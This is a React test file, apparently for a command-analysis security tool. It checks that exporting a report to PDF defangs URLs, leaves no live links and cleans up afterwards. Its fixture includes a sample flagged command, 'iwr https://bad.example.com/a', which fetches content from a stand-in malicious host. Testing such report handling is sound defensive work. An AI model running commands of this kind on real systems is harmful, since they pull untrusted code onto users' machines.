// @vitest-environment happy-dom
import { act } from "react";
import { createRoot } from "react-dom/client";
import { afterEach, expect, test, vi } from "vitest";
import { commandCase } from "../../utils/caseReport";
import ExportPanel from "./ExportPanel";

globalThis.IS_REACT_ACT_ENVIRONMENT = true;
afterEach(() => { vi.useRealTimers(); document.body.innerHTML = ""; });

test("the PDF opens the print window with a page of its own, without one live link, and cleans up", async () => {
    vi.useFakeTimers();
    window.print = vi.fn();
    document.title = "Command Check";
    const data = { verdict: "DANGEROUS", summary: "It loads a program from https://bad.example.com/a.", findings: [], decoded_layers: [], limitations: "Text only.", indicators: { urls: ["hxxps://bad[.]example[.]com/a"], hosts: [], ips: [] } };
    const root = createRoot(document.body.appendChild(document.createElement("div")));
    await act(async () => root.render(<ExportPanel report={commandCase(data, "iwr https://bad.example.com/a", "Do not run this")} raw={data} kind="command" />));
    await act(async () => [...document.querySelectorAll("button")].find((b) => b.textContent === "Save as PDF").click());
    await act(async () => vi.advanceTimersByTime(100));
    const page = document.querySelector("body > .report");
    expect(window.print).toHaveBeenCalledTimes(1);
    expect(document.title).toMatch(/^Sentinel Command .* \d{4}-\d\d-\d\d$/);
    expect(page.textContent).toContain("hxxps://bad[.]example[.]com/a");
    expect(page.textContent).not.toMatch(/https?:\/\//);
    expect(page.querySelector("a")).toBeNull();
    expect(page.textContent).toContain("In the command");
    await act(async () => window.dispatchEvent(new Event("afterprint")));
    expect(document.querySelector(".report")).toBeNull();
    expect(document.title).toBe("Command Check");
    expect("report" in document.documentElement.dataset).toBe(false);
    await act(async () => root.unmount());
});
